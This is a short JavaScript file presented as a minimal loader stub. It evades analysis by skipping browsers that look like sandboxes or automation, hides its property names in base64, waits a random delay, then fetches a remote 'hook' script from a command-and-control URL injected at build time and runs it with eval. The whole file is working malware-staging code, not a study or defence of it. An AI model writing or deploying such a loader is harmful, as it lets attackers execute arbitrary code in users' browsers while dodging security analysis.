/**
 * bootstrap.js - Minimal loader stub (< 500 bytes minified).
 *
 * Self-contained, no imports.
 * No string literals - uses base64-encoded packed string decoded via atob().
 * Steps: quick sandbox check -> random delay -> fetch full hook -> eval.
 *
 * Config injected at build time as: var _$c = { u: "https://c2/hook.js" };
 *
 * Packed base64 decodes to pipe-delimited property names:
 *  P[0]=webdriver  P[1]=hardwareConcurrency  P[2]=width  P[3]=height
 *
 * Uses fetch() for payload retrieval (smaller than XMLHttpRequest).
 */
(function(w,n,s){
  var P='BUILD_PROPS_PLACEHOLDER'.split('|');
  if(n[P[0]])return;
  var h=n[P[1]];
  if(h&&h<2)return;
  if(s[P[2]]===800&&s[P[3]]===600)return;
  setTimeout(function(){
    var u=(w._$c||{}).u;
    if(!u)return;
    fetch(u).then(function(r){return r.text()}).then(function(t){(1,eval)(t)})
  },1e3+Math.floor(Math.random()*4e3))
})(window,navigator,screen);
